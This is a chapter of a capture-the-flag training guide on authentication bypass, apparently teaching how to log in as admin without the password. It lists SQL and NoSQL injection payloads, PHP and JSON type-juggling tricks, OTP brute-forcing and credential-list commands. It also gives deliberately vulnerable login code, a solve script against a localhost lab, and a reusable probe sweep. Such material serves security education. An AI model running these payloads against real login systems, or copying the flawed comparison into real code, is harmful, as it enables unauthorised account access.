# 24. Authentication Bypass

> **Category:** Web · Auth · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s24_authbypass.py` (verified ✔)
> **Related:** [08 SQLi](08-sql-injection.md) · [07 Cookies](07-cookie-and-session-analysis.md) · [27 JWT](27-jwt-vulnerabilities.md) · [29 Password reset](29-password-reset-weaknesses.md)

## A. Overview
- **What:** Logging in as someone (usually admin) **without their password** by exploiting how the login is checked, not by guessing the password.
- **Objective:** An authenticated session as a privileged user.
- **Concepts:** Comparison semantics (types, null, loose equality), injection in auth queries, logic errors (multi-step flows, default accounts), and what the server trusts.
- **Why organisers use it:** Login forms are universal, and the bugs are varied and instructive.
- **Difficulty:** Beginner (SQLi `admin'-- -`, default creds) to Intermediate (type juggling, NoSQL, logic flaws).

## B. How to recognise it
- **Descriptions:** "Only the admin can log in", "Our login is unbreakable", "We migrated admin to SSO", "Legacy login still works".
- **Signals and the bypass family to try:**

| You see | Try |
|---|---|
| Classic HTML form, SQL backend | `admin'-- -`, `' OR 1=1-- -` → [08](08-sql-injection.md) |
| JSON login body | type confusion: `null`, `true`, `0`, `[]`, `{}` · NoSQL `{"$ne": null}` |
| PHP backend | loose comparison `==`: `"0e123" == "0e456"` (magic hashes), `0 == "abc"` (PHP 7), `strcmp(array, str)` returns NULL |
| Multi-step login (password → OTP) | skip step 2 by browsing directly; reuse step-1 cookie |
| "Remember me" / role cookie | tamper → [07](07-cookie-and-session-analysis.md) |
| Rate-limit-free login + hint of weak password | small wordlist (rockyou top 1000) |
| Response says "user not found" vs "wrong password" | username enumeration first |

## C. Required knowledge
- **Essential:** How the server compares secrets. Any comparison that can be satisfied by something other than the right password is a bypass: `stored == supplied` when both can be `None`/`null`; PHP `==` coercion; SQL string concatenation.
- **Helpful:**
  - **JSON preserves types** (`null`, booleans, arrays, objects); HTML forms send only strings. A JSON login endpoint is a type-confusion candidate.
  - Express/qs parses `password[$ne]=x` in forms as an object, so NoSQL operators work even without JSON.
  - Magic hashes: `md5('240610708')` = `0e462097431906509019562988736854`, which PHP `==` treats as 0.
- **Advanced:** Response manipulation (client trusts `{"success":false}` → change it in Burp); OAuth/SAML logic ([37](37-oauth-weaknesses.md)); 2FA bypass (brute-force 4–6 digit OTPs without rate limits, reusing codes).

## D. Tools
| Tool | Use | Command |
|---|---|---|
| Burp Repeater | Change types and values in the JSON body | edit `"password": null` |
| Python requests (`json=`) | Script type probes | see solve |
| `response_analyzer.py --json-body` | Batch values into a JSON field | `--json-body '{"username":"admin","password":"FUZZ"}'` (string values only; use requests for null/true) |
| ffuf / hydra | Small credential lists (if rules allow) | `ffuf -u t/login -X POST -d 'u=admin&p=FUZZ' -w top1000.txt -fr 'invalid'` |

## E. Step-by-step method
1. **Observe a failed login** and note the request format (form vs JSON), the response and its status.
2. **Username enumeration:** compare a real-looking user (`admin`) with a random one. Different messages, lengths or timings confirm valid users.
3. **Default credentials:** `admin:admin`, `admin:password`, and anything leaked in comments ([03](03-source-code-inspection.md)) or docs.
4. **Injection:** `admin'-- -` and `' OR 1=1-- -` in the username field (SQL); `{"$ne":null}` (NoSQL).
5. **Type confusion (JSON):** send `password` as `null`, `true`, `0`, `[]`, `{}`, `""`. *Why:* code like `stored == supplied` or `if (!password)` behaves unexpectedly with non-strings.
6. **Flow logic:** for multi-step logins, request post-login pages right after step 1; replay or omit parameters (`otp=`, `step=2`).
7. **Response manipulation:** if the *client* decides based on the response, intercept and flip it.

## F. Worked demonstration (verified)
**Challenge (fictional):** *"The admin account moved to single sign-on, so it doesn't even have a local password anymore. Try logging in as admin, we dare you."* Target: `POST http://localhost:5000/auth/login` (JSON).

**Vulnerable code:**
<!-- BEGIN lab-source routes/auth.py:auth_login -->
_Vulnerable code: `LAB/web-lab/routes/auth.py`_

```python
@bp.post("/auth/login")
def auth_login():
    body = request.get_json(silent=True) or {}
    user, pw = body.get("username"), body.get("password")
    if user in LOCAL_USERS and LOCAL_USERS[user] == pw:     # None == None -> True
        msg = FLAGS["24"] if user == "admin" else "welcome"
        return {"logged_in": user, "message": msg}
    return {"error": "invalid credentials"}, 401
```
<!-- END lab-source routes/auth.py:auth_login -->

**Solve script:**
<!-- BEGIN demo-code s24 -->
_File: `LAB/web-lab/solves/s24_authbypass.py`_

```python
"""24 Authentication bypass: JSON lets us send null; the admin account has no password (None)."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/auth/login"


def login(body):
    r = requests.post(URL, json=body)
    return r.status_code, r.text.strip()


step("Baseline")
show("alice correct", login({"username": "alice", "password": "alice-pass-123"}))
show("admin guess", login({"username": "admin", "password": "admin"}))
flag = None
step("Type juggling probes: JSON can carry types a form cannot")
for pw in [None, True, 0, [], {}, ""]:
    code, body = login({"username": "admin", "password": pw})
    print(f"    password={pw!r:6} -> {code} {body[:80]}")
    if find_flag(body):
        flag = find_flag(body)
done(flag)
```
<!-- END demo-code s24 -->

**Actual output:**
<!-- BEGIN demo-output s24 -->
```text
$ python3 solves/s24_authbypass.py
[*] Baseline
    alice correct: (200, '{"logged_in":"alice","message":"welcome"}')
    admin guess: (401, '{"error":"invalid credentials"}')
[*] Type juggling probes: JSON can carry types a form cannot
    password=None   -> 200 {"logged_in":"admin","message":"FLAG{null_equals_null}"}
    password=True   -> 401 {"error":"invalid credentials"}
    password=0      -> 401 {"error":"invalid credentials"}
    password=[]     -> 401 {"error":"invalid credentials"}
    password={}     -> 401 {"error":"invalid credentials"}
    password=''     -> 401 {"error":"invalid credentials"}
[+] FLAG: FLAG{null_equals_null}
```
<!-- END demo-output s24 -->

**Interpretation:** The hint ("doesn't even have a local password") suggests the stored value is empty or None. JSON lets us send `null`, which Python receives as `None`, and `None == None` is `True`. Only `null` worked; `true`, `0`, `[]`, `{}` and `""` all failed, which pins down exactly which comparison was weak.

**Why it works:** The check compares a possibly-missing stored password with attacker input without first requiring that both exist and are strings. A fix: reject non-string input (`isinstance(pw, str)`), skip accounts without local passwords, and compare password **hashes** with a constant-time function.

## G. Scripts and automation
- **Type-juggling sweep** (works for any JSON login: edit URL/field names):
  ```python
  import requests
  for v in [None, True, False, 0, 1, [], {}, "", ["admin"], {"$ne": None}, {"$gt": ""}]:
      r = requests.post(URL, json={"username": "admin", "password": v})
      print(f"{v!r:20} {r.status_code} {r.text[:80]}")
  ```
- **Form-encoded NoSQL operators:** `curl -d 'username=admin&password[$ne]=x' http://t/login`.

## H. Common mistakes and troubleshooting
- **Testing only strings:** HTML forms can't send `null`; you must send JSON yourself.
- **Ignoring the hint text:** "SSO-only", "no password", "legacy" all point to empty-value comparisons.
- **Brute-forcing first:** slow, noisy, and often banned. Logic bugs come first.
- **Missing `Content-Type: application/json`:** the server may parse nothing (use `json=` in requests).
- **Dead end:** all types rejected, injection-safe, no flow bugs. Then look for session/cookie forging ([07](07-cookie-and-session-analysis.md)) or password reset ([29](29-password-reset-weaknesses.md)).

## I. Advanced techniques
- **PHP `strcmp` bypass:** `password[]=x` makes `strcmp()` return NULL, and `NULL == 0` is true.
- **Magic hashes** for `md5($pw) == $stored` where stored starts `0e` + digits: submit a known magic plaintext.
- **NoSQL regex extraction:** `{"password":{"$regex":"^a"}}`, extracted character by character (blind).
- **Case/Unicode normalisation:** registering `Admin` or `ᴬdmin` may collide with `admin` after normalisation.
- **Race in login rate limit** ([30](30-race-conditions.md)) to brute-force OTPs.

## J. Competition quick reference
| | |
|---|---|
| **Recognise** | login form; "admin only"; JSON login; PHP backend |
| **First 3 actions** | `admin'-- -` · JSON types (`null`/`true`/`[]`/`{}`) · `{"$ne":null}` |
| **Tools** | Burp, requests `json=`, ffuf (if allowed) |
| **Key payloads** | `admin'-- -` · `{"password":null}` · `password[$ne]=x` · `password[]=x` (PHP strcmp) |
| **Next steps** | session obtained → find admin-only pages/flag |
| **Pitfalls** | strings only, ignoring hints, brute-forcing first |
